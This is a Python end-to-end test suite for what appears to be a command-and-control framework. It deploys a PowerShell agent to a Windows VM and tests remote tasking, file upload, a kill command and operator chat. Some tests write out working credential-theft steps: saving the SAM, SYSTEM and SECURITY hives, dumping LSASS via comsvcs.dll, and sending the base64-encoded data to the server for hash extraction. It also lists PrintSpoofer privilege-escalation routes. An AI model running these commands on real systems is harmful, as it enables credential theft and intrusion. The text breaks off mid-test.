"""End-to-end integration tests with full stack + winbox exec.

These tests spin up a real server + listener, deploy a PowerShell agent
via `winbox exec`, and verify the full agent lifecycle through ParadigmAPI.

Requires: a running Windows VM accessible via `winbox exec`.
Marked with @pytest.mark.e2e — skip in CI with: pytest -m "not e2e"
"""

import os
import shutil
import subprocess
import tempfile
import time
from threading import Thread

from pathlib import Path

import pytest
import werkzeug.serving

from paradigm.api import ParadigmAPI
from paradigm.server import ParadigmServer

WINBOX_AVAILABLE = shutil.which("winbox") is not None
_REPO_DIST = str(Path(__file__).resolve().parent.parent / "client" / "dist")

# Callback IP reachable from the Windows VM — configure per environment
CALLBACK_IP = os.environ.get("PARADIGM_CALLBACK_IP", "10.0.0.1")


class FullStack:
    """Container for full stack test context."""
    def __init__(self, api, listener_info, storage_dir, server=None):
        self.api = api
        self.listener_info = listener_info
        self.storage_dir = storage_dir
        self.server = server

    def __iter__(self):
        """Allow unpacking as (api, listener_info) for backwards compat."""
        return iter((self.api, self.listener_info))


@pytest.fixture
def full_stack():
    """Start server + listener, return FullStack (unpackable as (api, listener_info))."""
    tmpdir = tempfile.mkdtemp(prefix="paradigm-e2e-")
    storage_dir = os.path.join(tmpdir, "uploads")
    os.makedirs(storage_dir, exist_ok=True)

    server = ParadigmServer(
        bind_ip="127.0.0.1",
        bind_port=0,
        tls=False,
        storage_dir=storage_dir,
        dist_dir=_REPO_DIST,
    )
    http_server = werkzeug.serving.make_server("127.0.0.1", 0, server.app)
    srv_port = http_server.socket.getsockname()[1]
    Thread(target=http_server.serve_forever, daemon=True).start()

    api = ParadigmAPI.login(
        f"http://127.0.0.1:{srv_port}",
        "paradigm",
        server.auth.seeded_password,
    )

    # Create a listener on a random port
    listener_info = api.create_listener({
        "bind_port": 0,
        "bind_host": "0.0.0.0",
        "callback_host": CALLBACK_IP,
        "tls": False,
        "name": "test-listener",
    })

    yield FullStack(api, listener_info, storage_dir, server=server)

    api.stop_polling()
    http_server.shutdown()


def _spawn_agent(api, listener_info):
    """Deploy agent via winbox exec --bg (non-blocking)."""
    stager_cmd = api.get_stager_cmd(listener_info["id"])
    assert stager_cmd is not None, "get_stager_cmd returned None"
    subprocess.run(
        ["winbox", "exec", "--bg", stager_cmd],
        check=True,
    )


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_registration(full_stack):
    """Spawn agent via winbox, verify it registers."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    assert agent["hostname"]
    assert agent["username"]


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_exec_whoami(full_stack):
    """Spawn agent, run whoami, verify output."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)

    result = api.exec(agent["id"], "whoami", timeout=30)
    assert result["status"] == "completed"
    assert result["ok"] is True
    assert len(result["result"].strip()) > 0


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_exec_multiple_commands(full_stack):
    """Run several commands sequentially on an agent."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    r1 = api.exec(aid, "whoami", timeout=30)
    assert r1["ok"]

    r2 = api.exec(aid, "hostname", timeout=30)
    assert r2["ok"]

    r3 = api.exec(aid, "Get-Location | Select -Expand Path", timeout=30)
    assert r3["ok"]
    assert len(r3["result"].strip()) > 0


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_failed_command(full_stack):
    """Verify a bad command returns completed/failed status."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)

    result = api.exec(agent["id"], "Get-FakeNonexistentCmdlet", timeout=30)
    assert result["status"] in ("completed", "failed")


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_full_lifecycle(full_stack):
    """Full lifecycle: spawn agent, list it, task it, delete it."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Verify it shows in agent list
    assert any(a["id"] == aid for a in api.get_agents())

    # Task it
    result = api.exec(aid, "whoami", timeout=30)
    assert result["ok"]

    # Delete it
    api.delete_agent(aid)

    # Verify it's gone
    time.sleep(2)
    assert not any(a["id"] == aid for a in api.get_agents())


# ── Agent metadata ────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_metadata_fields(full_stack):
    """Verify agent registration populates all expected metadata fields."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    assert agent["hostname"], "hostname must be non-empty"
    assert agent["username"], "username must be non-empty"
    assert agent["pid"], "pid must be non-empty"
    assert agent["ip"], "ip must be non-empty"
    assert agent["id"], "id must be non-empty"
    assert agent["first_seen"], "first_seen must be non-empty"
    assert agent["last_seen"], "last_seen must be non-empty"


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_arch_and_proc(full_stack):
    """Verify agent registration populates arch and proc fields."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)

    assert "arch" in agent, f"arch field missing from agent dict, keys: {list(agent.keys())}"
    assert agent["arch"] in ("x64", "x86"), f"arch must be x64 or x86, got: {agent['arch']!r}"

    assert "proc" in agent, f"proc field missing from agent dict, keys: {list(agent.keys())}"
    assert agent["proc"] not in ("", "unknown", None), f"proc must be a real process name, got: {agent['proc']!r}"


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_hostname_matches_output(full_stack):
    """Verify agent's hostname field matches actual hostname command output."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    result = api.exec(agent["id"], "hostname", timeout=30)
    assert result["ok"]
    assert agent["hostname"].lower() == result["result"].strip().lower()


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_username_matches_env(full_stack):
    """Verify agent's username field matches $env:USERNAME."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    result = api.exec(agent["id"], "$env:USERNAME", timeout=30)
    assert result["ok"]
    assert agent["username"].lower() == result["result"].strip().lower()


# ── CWD tracking ─────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_cwd_tracking(full_stack):
    """Verify cwd updates after cd to a different directory."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # cd to C:\Windows and run a command (Post-Result sends cwd)
    result = api.exec(aid, "cd C:\\Windows; Get-Location | Select -Expand Path", timeout=30)
    assert result["ok"]
    assert "windows" in result["result"].strip().lower()

    # The cwd field on the result should reflect the new directory
    assert "cwd" in result
    assert "windows" in result["cwd"].lower()


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_cwd_persists_across_commands(full_stack):
    """Verify working directory persists across sequential commands."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # cd to C:\Windows
    r1 = api.exec(aid, "cd C:\\Windows", timeout=30)
    assert r1["ok"]

    # Next command should still be in C:\Windows
    r2 = api.exec(aid, "Get-Location | Select -Expand Path", timeout=30)
    assert r2["ok"]
    assert "windows" in r2["result"].strip().lower()


# ── File upload ───────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_file_upload(full_stack):
    """Have the agent create a temp file and upload it via Invoke-UploadFile."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Create a temp file on the target and upload it
    ps_cmd = (
        "$f = Join-Path $env:TEMP 'paradigm-test-upload.txt'; "
        "'hello from paradigm e2e' | Set-Content $f; "
        "Invoke-UploadFile $f; "
        "Remove-Item $f"
    )
    result = api.exec(aid, ps_cmd, timeout=30)
    assert result["ok"]

    # Verify the file arrived on the server's storage_dir
    uploaded = os.path.join(full_stack.storage_dir, "paradigm-test-upload.txt")
    # Give a moment for the upload to be written
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        if os.path.exists(uploaded):
            break
        time.sleep(0.5)
    assert os.path.exists(uploaded), f"uploaded file not found at {uploaded}"
    with open(uploaded) as f:
        content = f.read()
    assert "hello from paradigm e2e" in content


# ── Multiple agents ───────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_multiple_agents(full_stack):
    """Spawn two agents, verify both register and can be tasked independently."""
    api, listener_info = full_stack

    _spawn_agent(api, listener_info)
    agent1 = api.wait_for_agent(timeout=30)

    _spawn_agent(api, listener_info)
    agent2 = api.wait_for_agent(timeout=30)

    assert agent1["id"] != agent2["id"]

    agents = api.get_agents()
    assert len(agents) >= 2

    # Task them independently
    r1 = api.exec(agent1["id"], "$env:USERNAME", timeout=30)
    r2 = api.exec(agent2["id"], "$env:COMPUTERNAME", timeout=30)
    assert r1["ok"]
    assert r2["ok"]
    assert len(r1["result"].strip()) > 0
    assert len(r2["result"].strip()) > 0


# ── Agent re-registration ────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_agent_reregisters_after_deletion(full_stack):
    """Delete an agent while it's running; verify it re-registers on next checkin."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    old_id = agent["id"]

    # Delete it server-side
    api.delete_agent(old_id)
    time.sleep(1)
    assert not any(a["id"] == old_id for a in api.get_agents())

    # The agent's next checkin gets "re-register" response, so it re-registers
    # with a new UUID
    new_agent = api.wait_for_agent(timeout=30)
    assert new_agent["id"] != old_id
    assert new_agent["hostname"] == agent["hostname"]


# ── Queued jobs ───────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_queued_jobs_all_complete(full_stack):
    """Queue multiple jobs before the agent processes them, verify all complete."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Queue 5 jobs rapidly (don't wait between them)
    jobs = []
    for i in range(5):
        job = api.enqueue(aid, f"Write-Output 'job-{i}'")
        jobs.append(job)

    # Wait for all to complete
    for job in jobs:
        result = api.wait_for_job(job["id"], timeout=60)
        assert result["status"] == "completed", f"job {job['id'][:8]} did not complete"
        assert result["ok"]


# ── Job cancellation ─────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_cancel_pending_job_e2e(full_stack):
    """Enqueue jobs while agent is busy, cancel them, verify they never execute."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Occupy the agent with a long sleep
    sleep_job = api.enqueue(aid, "Start-Sleep 30")

    # Queue two more jobs behind it
    job2 = api.enqueue(aid, "Write-Output 'should-not-run-2'")
    job3 = api.enqueue(aid, "Write-Output 'should-not-run-3'")

    # Cancel the pending jobs immediately
    api.cancel_job(job2["id"])
    api.cancel_job(job3["id"])

    # Wait for the sleep job to complete (agent processes it)
    result = api.wait_for_job(sleep_job["id"], timeout=60)
    assert result["status"] == "completed"

    # Verify cancelled jobs stayed cancelled (never dispatched/executed)
    j2 = api.get_job(job2["id"])
    j3 = api.get_job(job3["id"])
    assert j2["status"] == "cancelled"
    assert j3["status"] == "cancelled"


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_cancel_nonexistent_job_e2e(full_stack):
    """cancel_job on a nonexistent ID raises HTTPError."""
    import requests
    api, _ = full_stack
    with pytest.raises(requests.HTTPError):
        api.cancel_job("nonexistent")


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_status_cancelled_counter_e2e(full_stack):
    """Verify /status cancelled counter increments after cancelling a job."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    job = api.enqueue(aid, "sleep 999")
    api.cancel_job(job["id"])

    status = api.get_status()
    assert status["cancelled"] >= 1


# ── Status counters ───────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_status_reflects_state(full_stack):
    """Verify /status counters match actual state."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    status = api.get_status()
    assert status["agents"] == 1

    # Run a command and verify completed count goes up
    completed_before = status["completed"]
    api.exec(aid, "whoami", timeout=30)

    status = api.get_status()
    assert status["completed"] > completed_before


# ── Large output ──────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_large_output(full_stack):
    """Run a command that produces substantial output."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)

    result = api.exec(agent["id"], "Get-ChildItem C:\\Windows\\System32 -Name | Select-Object -First 50", timeout=30)
    assert result["ok"]
    lines = result["result"].strip().splitlines()
    assert len(lines) >= 10, f"expected at least 10 lines, got {len(lines)}"


# ── PowerShell pipeline ──────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_powershell_pipeline(full_stack):
    """Test a multi-stage PowerShell pipeline."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)

    result = api.exec(
        agent["id"],
        "Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 5 | Format-Table Name, Id, WorkingSet64 -AutoSize | Out-String",
        timeout=30,
    )
    assert result["ok"]
    output = result["result"].strip()
    assert "Name" in output
    assert len(output) > 20


# ── Environment variables ────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_env_vars(full_stack):
    """Read multiple environment variables."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    r1 = api.exec(aid, "$env:COMPUTERNAME", timeout=30)
    assert r1["ok"]
    assert r1["result"].strip() == agent["hostname"]

    r2 = api.exec(aid, "$env:SystemRoot", timeout=30)
    assert r2["ok"]
    assert "windows" in r2["result"].strip().lower()

    r3 = api.exec(aid, "$env:PROCESSOR_ARCHITECTURE", timeout=30)
    assert r3["ok"]
    assert r3["result"].strip() in ("AMD64", "x86", "ARM64")


# ── Event callbacks (real agent) ──────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_event_callbacks_with_real_agent(full_stack):
    """Verify on_event fires agent_new and job_done with a real agent."""
    api, listener_info = full_stack

    events = []
    api.on_event(lambda evt, data: events.append((evt, data)))
    api.start_polling()

    # Wait for baseline poll
    time.sleep(2)

    _spawn_agent(api, listener_info)
    agent = api.wait_for_agent(timeout=30)

    # Wait for agent_new event
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        if any(e[0] == "agent_new" for e in events):
            break
        time.sleep(0.5)
    assert any(e[0] == "agent_new" for e in events), "agent_new event not fired"

    # Enqueue a job (don't use api.exec which steals the completion from the poller)
    job = api.enqueue(agent["id"], "whoami")

    # Wait for job_done event (detected by background _poll_jobs thread)
    deadline = time.monotonic() + 30
    while time.monotonic() < deadline:
        if any(e[0] == "job_done" for e in events):
            break
        time.sleep(0.5)
    assert any(e[0] == "job_done" for e in events), "job_done event not fired"


# ── Second listener ──────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_second_listener(full_stack):
    """Create a second listener, spawn an agent on it, verify it works."""
    api, listener_info = full_stack

    # Create a second listener
    listener2 = api.create_listener({
        "bind_port": 0,
        "bind_host": "0.0.0.0",
        "callback_host": CALLBACK_IP,
        "tls": False,
        "name": "test-listener-2",
    })

    # Refresh listener cache
    api.listeners = api.get_listeners()
    assert len(api.listeners) == 2

    # Spawn agent on the second listener
    stager_cmd = api.get_stager_cmd(listener2["id"])
    assert stager_cmd is not None
    subprocess.run(["winbox", "exec", "--bg", stager_cmd], check=True)

    agent = api.wait_for_agent(timeout=30)
    result = api.exec(agent["id"], "whoami", timeout=30)
    assert result["ok"]

    # Clean up second listener
    api.delete_listener(listener2["id"])
    api.listeners = api.get_listeners()
    assert len(api.listeners) == 1


# ── Stager content ────────────────────────────────────────────────


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_kill_agent(full_stack):
    """Send __kill__ to agent, verify it stops checking in and is marked killed."""
    api, listener_info = full_stack
    _spawn_agent(api, listener_info)

    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Confirm the agent is alive and responsive
    result = api.exec(aid, "whoami", timeout=30)
    assert result["ok"]

    # Send kill command
    result = api.exec(aid, "__kill__", timeout=30)
    assert result["status"] == "completed"
    assert result["ok"]

    # Helper to fetch single agent via REST
    def get_agent(agent_id):
        import requests as req
        r = req.get(f"{api.server_url}/agents/{agent_id}",
                     headers=api._headers(), timeout=5)
        assert r.status_code == 200
        return r.json()

    # Verify agent is marked as killed
    agent_info = get_agent(aid)
    assert agent_info["status"] == "killed"

    # Wait a few seconds and verify the agent stopped checking in
    last_seen_before = agent_info["last_seen"]
    time.sleep(5)
    agent_info = get_agent(aid)
    assert agent_info["last_seen"] == last_seen_before, "agent should have stopped checking in after kill"
    assert agent_info["status"] == "killed"


@pytest.mark.e2e
def test_auth_bad_credentials(full_stack):
    """Login with wrong password returns ConnectionError."""
    api, _ = full_stack
    # Extract server URL from the working API instance
    server_url = api.server_url
    with pytest.raises(ConnectionError, match="invalid credentials"):
        ParadigmAPI.login(server_url, "paradigm", "wrong-password")


@pytest.mark.e2e
def test_auth_bad_username(full_stack):
    """Login with nonexistent user returns ConnectionError."""
    api, _ = full_stack
    with pytest.raises(ConnectionError, match="invalid credentials"):
        ParadigmAPI.login(api.server_url, "nonexistent", "whatever")


@pytest.mark.e2e
def test_auth_missing_token_returns_401(full_stack):
    """API routes return 401 when no token is provided."""
    import requests as req
    api, _ = full_stack
    r = req.get(f"{api.server_url}/agents", timeout=5)
    assert r.status_code == 401


@pytest.mark.e2e
def test_auth_invalid_token_returns_401(full_stack):
    """API routes return 401 when a bogus token is provided."""
    import requests as req
    api, _ = full_stack
    r = req.get(
        f"{api.server_url}/agents",
        headers={"Authorization": "Bearer fake-token-12345"},
        timeout=5,
    )
    assert r.status_code == 401


@pytest.mark.e2e
def test_all_api_routes_require_auth(full_stack):
    """Verify all API prefixes return 401 without a token."""
    import requests as req
    server_url = full_stack.api.server_url

    routes = [
        ("GET", "/agents"),
        ("GET", "/jobs/nonexistent"),
        ("GET", "/status"),
        ("GET", "/listeners"),
        ("GET", "/chat"),
        ("POST", "/chat"),
        ("GET", "/payloads/types"),
        ("POST", "/secretsdump"),
        ("POST", "/snaffler/check"),
        ("POST", "/snaffler/content"),
        ("GET", "/privesc/printspoofer"),
        ("GET", "/privesc/printspoofer/exe/PrintSpooferLocal.exe"),
    ]

    for method, path in routes:
        r = req.request(method, f"{server_url}{path}", timeout=5)
        assert r.status_code == 401, f"{method} {path} returned {r.status_code}, expected 401"


@pytest.mark.e2e
def test_auth_login_rate_limit(full_stack):
    """Verify login is rate-limited after repeated failed attempts."""
    import requests as req
    server_url = full_stack.api.server_url

    # Burn through 5 failed attempts
    for _ in range(5):
        r = req.post(
            f"{server_url}/auth/login",
            json={"username": "paradigm", "password": "wrong"},
            timeout=5,
        )
        assert r.status_code == 401

    # 6th attempt should be rate-limited
    r = req.post(
        f"{server_url}/auth/login",
        json={"username": "paradigm", "password": "wrong"},
        timeout=5,
    )
    assert r.status_code == 429

    # Even valid credentials should be blocked while rate-limited
    r = req.post(
        f"{server_url}/auth/login",
        json={"username": "paradigm", "password": full_stack.server.auth.seeded_password},
        timeout=5,
    )
    assert r.status_code == 429


@pytest.mark.e2e
def test_chat_two_operators(full_stack):
    """Create two operators, exchange messages, verify both see each other's messages."""
    import requests as req

    server_url = full_stack.api.server_url
    auth = full_stack.server.auth

    # Create two operator accounts
    auth.create_user("op1", "password1")
    auth.create_user("op2", "password2")

    # Login as both
    api1 = ParadigmAPI.login(server_url, "op1", "password1")
    api2 = ParadigmAPI.login(server_url, "op2", "password2")

    def post_chat(api, message):
        r = req.post(
            f"{server_url}/chat",
            json={"message": message},
            headers=api._headers(),
            timeout=5,
        )
        assert r.status_code == 200
        return r.json()

    def get_chat(api):
        r = req.get(
            f"{server_url}/chat",
            headers=api._headers(),
            timeout=5,
        )
        assert r.status_code == 200
        return r.json()

    # op1 sends a message
    msg1 = post_chat(api1, "hello from op1")
    assert msg1["username"] == "op1"
    assert msg1["message"] == "hello from op1"

    # op2 reads chat, should see op1's message
    chat = get_chat(api2)
    assert any(m["username"] == "op1" and m["message"] == "hello from op1" for m in chat)

    # op2 sends a message
    msg2 = post_chat(api2, "hello from op2")
    assert msg2["username"] == "op2"
    assert msg2["message"] == "hello from op2"

    # op1 reads chat, should see both messages
    chat = get_chat(api1)
    assert any(m["username"] == "op1" and m["message"] == "hello from op1" for m in chat)
    assert any(m["username"] == "op2" and m["message"] == "hello from op2" for m in chat)


@pytest.mark.e2e
def test_status_endpoint(full_stack):
    """Verify /status returns expected fields with correct initial values."""
    status = full_stack.api.get_status()

    # Should have all expected keys
    for key in ("agents", "listeners", "pending", "dispatched", "completed", "failed", "cancelled"):
        assert key in status, f"missing key: {key}"

    # No agents yet (no winbox spawned)
    assert status["agents"] == 0
    # Fixture creates one listener
    assert status["listeners"] >= 1
    # No jobs yet
    assert status["pending"] == 0
    assert status["dispatched"] == 0
    assert status["completed"] == 0
    assert status["failed"] == 0
    assert status["cancelled"] == 0


@pytest.mark.e2e
def test_listener_crud(full_stack):
    """Create, list, verify, and delete a listener over the full HTTP stack."""
    api = full_stack.api

    # Baseline: fixture already created one listener
    listeners_before = api.get_listeners()
    assert len(listeners_before) >= 1

    # Create a second listener
    new_listener = api.create_listener({
        "bind_port": 0,
        "bind_host": "0.0.0.0",
        "callback_host": CALLBACK_IP,
        "tls": False,
        "name": "crud-test-listener",
    })
    assert new_listener["id"]
    assert new_listener["name"] == "crud-test-listener"
    assert new_listener["bind_port"] > 0  # port 0 resolved to actual port

    # List should now have one more
    listeners_after = api.get_listeners()
    assert len(listeners_after) == len(listeners_before) + 1
    assert any(l["id"] == new_listener["id"] for l in listeners_after)

    # Stager should be available for the new listener
    stager = api.get_stager_info(new_listener["id"])
    assert stager is not None

    # Delete the new listener
    api.delete_listener(new_listener["id"])

    # Verify it's gone
    listeners_final = api.get_listeners()
    assert len(listeners_final) == len(listeners_before)
    assert not any(l["id"] == new_listener["id"] for l in listeners_final)


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_secretsdump(full_stack):
    """Save registry hives on agent, base64-encode them, post to /secretsdump."""
    import requests as req

    api, listener_info = full_stack
    _spawn_agent(api, listener_info)
    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Save hives to temp files on the target
    save_cmd = (
        "$t = $env:TEMP; "
        "reg save HKLM\\SAM $t\\SAM /y | Out-Null; "
        "reg save HKLM\\SYSTEM $t\\SYSTEM /y | Out-Null; "
        "reg save HKLM\\SECURITY $t\\SECURITY /y | Out-Null; "
        "Write-Output 'saved'"
    )
    result = api.exec(aid, save_cmd, timeout=60)
    assert result["ok"], f"reg save failed: {result.get('result', '')}"

    # Base64-encode each hive
    hives = {}
    for name in ("SAM", "SYSTEM", "SECURITY"):
        b64_cmd = f"[Convert]::ToBase64String([IO.File]::ReadAllBytes(\"$env:TEMP\\{name}\"))"
        r = api.exec(aid, b64_cmd, timeout=60)
        assert r["ok"], f"base64 encode {name} failed: {r.get('result', '')}"
        hives[name.lower()] = r["result"].strip()

    # Clean up temp files on target
    cleanup_cmd = (
        "Remove-Item $env:TEMP\\SAM, $env:TEMP\\SYSTEM, $env:TEMP\\SECURITY -Force -ErrorAction SilentlyContinue"
    )
    api.exec(aid, cleanup_cmd, timeout=30)

    # Post to /secretsdump
    r = req.post(
        f"{api.server_url}/secretsdump",
        json={"sam": hives["sam"], "system": hives["system"], "security": hives["security"]},
        headers=api._headers(),
        timeout=30,
    )
    assert r.status_code == 200, f"secretsdump returned {r.status_code}: {r.text}"
    data = r.json()

    # Should have output with at least the built-in Administrator account
    assert "output" in data
    output = data["output"]
    assert "Administrator" in output, f"expected Administrator in output: {output[:500]}"
    # SAM hashes have the format: username:rid:lmhash:nthash:::
    assert ":::" in output, f"expected SAM hash format in output: {output[:500]}"


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_lsassdump(full_stack):
    """Dump LSASS on agent via comsvcs.dll, base64-encode, post to /lsassdump."""
    import requests as req

    api, listener_info = full_stack
    _spawn_agent(api, listener_info)
    agent = api.wait_for_agent(timeout=30)
    aid = agent["id"]

    # Get LSASS PID
    pid_cmd = "(Get-Process lsass).Id"
    r = api.exec(aid, pid_cmd, timeout=30)
    assert r["ok"], f"get lsass pid failed: {r.get('result', '')}"
    lsass_pid = r["result"].strip()
    assert lsass_pid.isdigit(), f"expected numeric PID, got: {lsass_pid}"

    # Dump LSASS via comsvcs.dll
    dump_path = "C:\\Windows\\Temp\\lsass_test.dmp"
    try:
        dump_cmd = f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {lsass_pid} {dump_path} full"
        r = api.exec(aid, dump_cmd, timeout=60)
        # comsvcs.dll returns no stdout on success — just check the file exists
        verify_cmd = f"if (Test-Path '{dump_path}') {{ 'exists' }} else {{ throw 'dump not created' }}"
        r = api.exec(aid, verify_cmd, timeout=30)
        assert r["ok"], f"dump file check failed: {r.get('result', '')}"
        assert "exists" in r["result"]

        # Base64-encode the dump (can be large, so use streaming)
        b64_cmd = f"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{dump_path}'))"
        r = api.exec(aid, b64_cmd, timeout=120)
        assert r["ok"], f"base64 encode failed: {r.get('result', '')}"
        dump_b64 = r["result"].strip()
    finally:
        # Always clean up — LSASS dumps contain sensitive credential material
        api.exec(aid, f"Remove-Item '{dump_path}' -Force -ErrorAction SilentlyContinue", timeout=30)

    # Post to /lsassdump
    r = req.post(
        f"{api.server_url}/lsassdump",
        json={"dump": dump_b64},
        headers=api._headers(),
        timeout=120,
    )
    assert r.status_code == 200, f"lsassdump returned {r.status_code}: {r.text[:500]}"
    data = r.json()

    # pypykatz JSON should contain logon_sessions
    assert "logon_sessions" in data, f"expected logon_sessions in response: {list(data.keys())}"
    # There should be at least one logon session
    sessions = data["logon_sessions"]
    assert len(sessions) > 0, "expected at least one logon session"


@pytest.mark.e2e
def test_ntdsdump_missing_files(full_stack):
    """Verify /ntdsdump returns clean errors for missing files (no DC available)."""
    import requests as req

    api, _ = full_stack

    # Test with missing required fields
    r = req.post(
        f"{api.server_url}/ntdsdump",
        json={},
        headers=api._headers(),
        timeout=10,
    )
    assert r.status_code == 400
    assert "missing" in r.json()["error"].lower()

    # Test with non-existent file paths
    r = req.post(
        f"{api.server_url}/ntdsdump",
        json={"ntds_file": "nonexistent.dit", "system_file": "nonexistent.sys"},
        headers=api._headers(),
        timeout=10,
    )
    assert r.status_code == 404
    assert "not found" in r.json()["error"].lower()


@pytest.mark.e2e
def test_secretsdump_bad_base64(full_stack):
    """Verify /secretsdump returns clean 400 for invalid base64 data."""
    import requests as req

    api, _ = full_stack

    r = req.post(
        f"{api.server_url}/secretsdump",
        json={"sam": "not-valid-base64!!!", "system": "also-bad", "security": "nope"},
        headers=api._headers(),
        timeout=10,
    )
    assert r.status_code == 400
    assert "base64" in r.json()["error"].lower()


@pytest.mark.e2e
def test_lsassdump_bad_base64(full_stack):
    """Verify /lsassdump returns clean 400 for invalid base64 data."""
    import requests as req

    api, _ = full_stack

    r = req.post(
        f"{api.server_url}/lsassdump",
        json={"dump": "not-valid-base64!!!"},
        headers=api._headers(),
        timeout=10,
    )
    assert r.status_code == 400
    assert "base64" in r.json()["error"].lower()


@pytest.mark.e2e
def test_privesc_printspoofer_scripts(full_stack):
    """Verify GET /privesc/printspoofer returns both PS1 loader scripts."""
    import requests as req

    api = full_stack.api
    r = req.get(
